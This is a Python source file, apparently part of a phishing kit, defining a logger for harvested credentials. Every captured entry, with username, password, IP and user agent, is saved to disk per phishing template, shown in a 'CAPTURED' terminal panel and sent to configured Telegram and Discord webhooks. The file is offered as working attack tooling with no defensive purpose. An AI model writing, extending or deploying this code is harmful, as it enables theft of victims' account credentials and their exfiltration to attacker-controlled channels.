import json
from datetime import datetime
from pathlib import Path
from rich.console import Console
from rich.panel import Panel
from core.webhooks import send_telegram, send_discord
import yaml

console = Console()

class CaptureLogger:
    def __init__(self, template: str, config: dict = None):
        self.template = template
        self.config = config or {}
        self.dir = Path("captures") / template
        self.dir.mkdir(parents=True, exist_ok=True)
        self.file = self.dir / f"{datetime.now().strftime('%Y%m%d_%H%M%S')}.jsonl"

    def log(self, data: dict):
        entry = {
            "timestamp": datetime.now().isoformat(),
            "template": self.template,
            **data
        }

        # Write to disk
        with open(self.file, "a", encoding="utf-8") as f:
            f.write(json.dumps(entry) + "\n")

        # Terminal
        console.print(Panel(
            f"[bold red]CAPTURED[/]\n"
            f"User : {entry.get('username', 'N/A')}\n"
            f"Pass : {entry.get('password', 'N/A')}\n"
            f"IP   : {entry.get('ip', 'N/A')}\n"
            f"UA   : {str(entry.get('user_agent', ''))[:70]}...",
            title=f"[bold]{self.template.upper()}[/]",
            border_style="red"
        ))

        # Webhooks
        wh = self.config.get("webhooks", {})
        if wh.get("telegram", {}).get("enabled"):
            send_telegram(
                wh["telegram"].get("bot_token"),
                wh["telegram"].get("chat_id"),
                entry
            )
        if wh.get("discord", {}).get("enabled"):
            send_discord(
                wh["discord"].get("webhook_url"),
                entry
            )
